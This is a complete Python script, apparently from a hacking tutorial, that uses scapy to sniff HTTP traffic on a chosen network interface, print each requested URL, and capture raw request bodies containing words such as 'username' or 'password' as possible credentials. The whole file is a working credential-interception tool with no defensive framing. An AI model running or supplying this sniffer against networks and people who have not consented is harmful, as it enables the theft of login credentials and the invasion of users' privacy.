#!/usr/bin/env python3

import argparse
import scapy.all as scapy
from scapy.layers import http


def get_arguments():
    parser = argparse.ArgumentParser(description="Sniff HTTP traffic on a network interface")
    parser.add_argument("-i", "--interface", dest="interface", required=True, help="Interface to sniff on (e.g. eth0)")
    return parser.parse_args()


def get_url(packet):
    host = packet[http.HTTPRequest].Host.decode()
    path = packet[http.HTTPRequest].Path.decode()
    return host + path


def get_login_info(packet):
    if packet.haslayer(scapy.Raw):
        load = packet[scapy.Raw].load.decode(errors="ignore")
        keywords = ["username", "password", "user", "login", "pass"]
        for keyword in keywords:
            if keyword in load:
                return load
    return None


def process_sniffed_packet(packet):
    if packet.haslayer(http.HTTPRequest):
        url = get_url(packet)
        print(f"[+] HTTP Request >> {url}")

        login_info = get_login_info(packet)
        if login_info:
            print(f"\n\n[+] Possible credentials >> {login_info}\n\n")


def sniff(interface):
    scapy.sniff(iface=interface, store=False, prn=process_sniffed_packet)


if __name__ == "__main__":
    options = get_arguments()
    sniff(options.interface)
